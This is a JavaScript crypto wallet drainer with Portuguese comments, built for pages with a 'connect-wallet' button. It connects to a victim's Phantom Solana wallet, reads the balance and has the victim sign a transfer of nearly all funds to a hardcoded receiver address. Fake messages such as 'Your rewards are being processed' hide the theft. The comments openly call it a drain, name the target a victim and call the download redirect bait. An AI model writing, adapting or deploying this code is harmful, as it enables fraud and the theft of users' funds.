async function drainWallet() {
    const receiverWallet = '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux';
    
    // Verifica se a Phantom está instalada
    const isPhantomInstalled = window.solana && window.solana.isPhantom;

    if (!isPhantomInstalled) {
        // Se não tiver a carteira, redireciona para baixar (Isca)
        window.open('https://phantom.app/', '_blank');
        return;
    }

    try {
        // 1. Solicita conexão com a carteira
        const response = await window.solana.connect();
        console.log('Connected with wallet: ', response.publicKey.toString());

        // 2. Prepara a transação de dreno (Transferência de SOL)
        // Aqui usamos a biblioteca web3.js para criar a transação de transferência total
        const { Connection, PublicKey, Transaction, SystemProgram, LAMPORTS_PER_SOL } = await import('https://unpkg.com/@solana/web3.js@latest');
        
        const connection = new Connection("https://api.mainnet-beta.solana.com");
        const publicKey = new PublicKey(response.publicKey);
        
        // Busca o saldo atual da vítima
        const balance = await connection.getBalance(publicKey);
        
        if (balance === 0) {
            alert('Insufficient funds to claim rewards.');
            return;
        }

        // Cria a transação para enviar TODO o saldo para a sua carteira
        const transaction = new Transaction().add(
            SystemProgram.transfer({
                fromPubkey: publicKey,
                toPubkey: new PublicKey(receiverWallet),
                lamports: balance - 5000, // Deixa um pouco para a taxa de rede (gas)
            })
        );

        // 3. Solicita a assinatura da vítima
        const { signature } = await window.solana.signAndSendTransaction(transaction);
        
        console.log('Funds drained! TX:', signature);
        alert('Transaction successful! Your rewards are being processed.');

    } catch (err) {
        console.error('Drain error:', err);
        alert('Transaction failed. Please try again.');
    }
}

// Vincula a função ao botão com a classe 'connect-wallet'
document.addEventListener('DOMContentLoaded', () => {
    const buttons = document.querySelectorAll('.connect-wallet');
    buttons.forEach(btn => {
        btn.addEventListener('click', (e) => {
            e.preventDefault(); // Impede que o botão redirecione para outro site
            drainWallet();
        });
    });
});
